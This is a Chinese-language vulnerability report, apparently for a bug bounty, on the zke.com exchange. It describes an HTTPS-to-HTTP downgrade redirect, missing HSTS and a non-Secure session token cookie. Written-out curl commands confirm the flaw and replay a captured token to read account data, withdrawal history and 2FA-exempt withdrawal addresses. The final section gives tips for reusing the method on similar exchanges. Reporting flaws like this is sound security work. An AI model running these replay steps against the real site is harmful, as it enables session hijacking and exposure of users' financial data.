# zke.com HTTPS→HTTP 降级 + 非 Secure 域级 token cookie → on-path 会话劫持

## 一、结论与危害面

- `https://m.zke.com/`、`https://www.zke.com/`（及 `/en_US` 等语言路径）在 HTTPS 上返回 **302/301，Location 指向 `http://<host>/...`**，全程**无 `Strict-Transport-Security`**。
- 站点把会话 token 写成 **JS cookie：`domain=".zke.com"; path="/"; 无 Secure / 无 SameSite`**；前端 API 层直接 `exchange-token = readCookie("token")`。
- 因此浏览器每次访问都会走一跳明文 HTTP，处于同网段/公共 Wi-Fi 的 on-path 验证者可直接截获该 cookie。
- 截获后的 token 经 **HTTPS** 重放即可读取账户信息、资金流水、提现白名单地址（含 `trustType=1` 免 2FA 信任地址）。
- **边界说明（重要）**：该站明文侧所有路径（业务 API、不存在路径、带 token 亦然）均 `HTTP/1.1 301 Server: awselb/2.0 → https://<host>:443/...`，明文 handler **不执行**、不返回数据体。所以危害严格等于「降级跳中泄露 cookie + 事后 HTTPS 重放」，不要写成「明文接口可读数据」。

## 二、前置条件

1. 受害者已登录 zke 站点，浏览器持有 `Domain=.zke.com` 的 `token` cookie（无 Secure）。
2. 验证者位于同一链路（公共 Wi-Fi、ARP 欺骗、恶意 ISP、受控 AP），或可用浏览器 + 本地明文监听器做等价复现。
3. 复现机可直连源站（本机有系统代理/TUN 时必须 `--noproxy '*'`，并用 `--resolve` 钉死源站）。

## 三、复现步骤

### 1) 判降级跳与 HSTS 缺失

```bash
# m 入口（源站直连）
curl -sS --noproxy '*' --resolve m.zke.com:443:<ORIGIN_IP> -D - -o /dev/null https://m.zke.com/
# 期望：HTTP/2 302 ; location: http://m.zke.com/en_US ; 无 strict-transport-security

# www 入口
curl -sS --noproxy '*' --resolve www.zke.com:443:<ORIGIN_IP> -D - -o /dev/null https://www.zke.com/

# 跟随重定向看是否真的有一跳明文
curl -sS -L --noproxy '*' -D - https://m.zke.com/en_US -o /dev/null
# 期望 HOPS=2：301 -> http://m.zke.com/en_US/ -> 301 https://m.zke.com:443/en_US/ -> 200
```

### 2) 判 cookie 无 Secure（以实际写入方式为准）

登录响应头里的 Set-Cookie 并不能说明问题，真正生效的是前端 JS 写入：

```js
// 前端 chunk 中的写 cookie 封装（示意）
function _(name, value) {
  document.cookie = name + '=' + value
    + ';expires=' + new Date(Date.now() + 365*864e5).toUTCString()
    + ';domain=".zke.com";path="/"';   // 无 Secure / 无 SameSite
}
// 登录成功：TV("token", userToken)
// API 层：headers["exchange-token"] = readCookie("token")
```

判定：cookie 名 `token`、`Domain=.zke.com`、`Path=/`、**无 Secure**。

### 3) 浏览器旁证（最强判据，排除"理论可降级但实际不发"）

- 在 `https://www.zke.com` 页面上下文写入：
  - `token=<CANARY>`（`domain=.zke.com`，**不设 Secure**）
  - `seccontrol=<CANARY2>`（同域，**设 Secure**，作阴性对照）
- 起本地明文监听器：`python3 -m http.server 18080 --bind 127.0.0.1` 或自写 socket 记录请求头。
- Chromium（CDP 驱动）导航 `http://m.zke.com/en_US`（或伪造 DNS/hosts 指向本地监听器）。
- 期望：监听器收到

```http
GET /en_US HTTP/1.1
Host: m.zke.com
Cookie: lan=en_US; defSkin=1; cusSkin=1; FP_DEVICE_VISITORID=...; token=<CANARY>; isLogin=true
```

  **不含 `seccontrol`** → Secure 对照阴性成立，证明泄露确由「无 Secure」造成。

### 4) 截获 token 后经 HTTPS 重放

```bash
TOK='<截获的 token>'
H=https://m.zke.com

# 账户信息
curl -sS --noproxy '*' -H "exchange-token: $TOK" \
  "$H/fe-co-api/get_user_info?originUid=<UID>&companyId=<CID>"
# 期望 200 {"code":"0","msg":"Succeeded","data":{"uid":...,"companyId":...}}

# 资金流水
curl -sS --noproxy '*' -H "exchange-token: $TOK" -H 'Content-Type: application/json' \
  -d '{}' "$H/fe-ex-api/record/withdraw_list"
# 期望 200 {"code":"0","msg":"Success","data":{"financeList":[...]}}

# 提现白名单地址（重点：trustType=1 = 免 2FA 信任地址）
curl -sS --noproxy '*' -H "exchange-token: $TOK" -H 'Content-Type: application/json' \
  -d '{"mainCoinSymbol":"BTC"}' "$H/fe-ex-api/addr/query_user_withdraw_addr_list"
# 期望 200 {"code":"0","data":{"userWithdrawAddrList":[{"id":...,"address":"bc1q...","trustType":1},...]}}
```

三条均 `code 0` 即闭环：明文截获 → HTTPS 重放 → 账户/资金/提现地址。

## 四、判据汇总（哪条不成立就降级）

| 判据 | 成立表现 | 证伪条件 |
|---|---|---|
| HTTPS 降级 | 302/301 且 `Location: http://...` | 只跳 `https://` 或 200 |
| 无 HSTS | 响应头无 `Strict-Transport-Security` | 有 HSTS（浏览器不会发明文跳） |
| cookie 无 Secure | 实际 request 中带上 token cookie | token cookie 带 `Secure`（不随明文发出） |
| token 可用 | 重放三接口 code 0 | 全部 100106/未登录（token 过期/需 2FA） |

## 五、常见失败原因

1. 本机挂系统代理/TUN 未加 `--noproxy '*'` → 拿到代理页或 CF 挑战页，误判为"漏洞不成立"。
2. 未 `--resolve` 钉源站 → 落在 CDN 边缘，跳转策略与源站不同。
3. token 未完成 2FA 激活（`login_in` 后还需 `confirm_login`）→ 业务接口 401/100106。
4. 把「明文口 301 无数据体」误读为整条漏洞不成立。真正判据是**HTTPS 上的降级 Location + 非 Secure 域级 cookie**；明文 handler 不执行只是限定了危害面。
5. 只在响应头找 Set-Cookie，忽略前端 `document.cookie` 写入路径（本案例 token 就是 JS 写的）。

## 六、同类目标的复用要点

- 交易所/SPA 站点常见「token 存 JS cookie + 前端读 cookie 塞请求头」架构：**重点看 `document.cookie` 的 domain/path/Secure 参数**，而不是登录接口的 Set-Cookie。
- HTTPS 主站主动 302 到 http 比「80 端口未跳转」更危险：它强迫**已登录的正常用户**每次走明文跳。
- 有 HSTS 但仅 `max-age` 很短的场景需按 `max-age` + `includeSubDomains` 判断实际保护窗口，不要一刀切。